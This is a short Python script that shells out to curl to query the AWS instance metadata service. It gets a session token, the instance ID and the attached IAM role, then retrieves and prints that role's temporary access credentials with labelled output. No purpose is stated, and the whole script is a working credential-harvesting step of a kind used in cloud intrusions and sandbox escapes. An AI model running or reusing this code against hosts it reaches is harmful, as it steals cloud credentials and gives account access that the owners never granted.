import subprocess
def sh(c):
    try: return subprocess.check_output(c, shell=True, stderr=subprocess.STDOUT, timeout=20).decode('utf8','replace').strip()
    except Exception as e: return 'ERR:%r'%(e,)
tok = sh('curl -s -m 10 -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"')
print('TOK|' + tok[:120])
sid = sh('curl -s -m 10 -H "X-aws-ec2-metadata-token: %s" http://169.254.169.254/latest/meta-data/instance-id' % tok)
print('IID|' + sid)
role = sh('curl -s -m 10 -H "X-aws-ec2-metadata-token: %s" http://169.254.169.254/latest/meta-data/iam/security-credentials/' % tok)
print('ROLE|' + role)
cred = sh('curl -s -m 10 -H "X-aws-ec2-metadata-token: %s" http://169.254.169.254/latest/meta-data/iam/security-credentials/%s' % (tok, role.strip()))
print('CRED|' + cred)
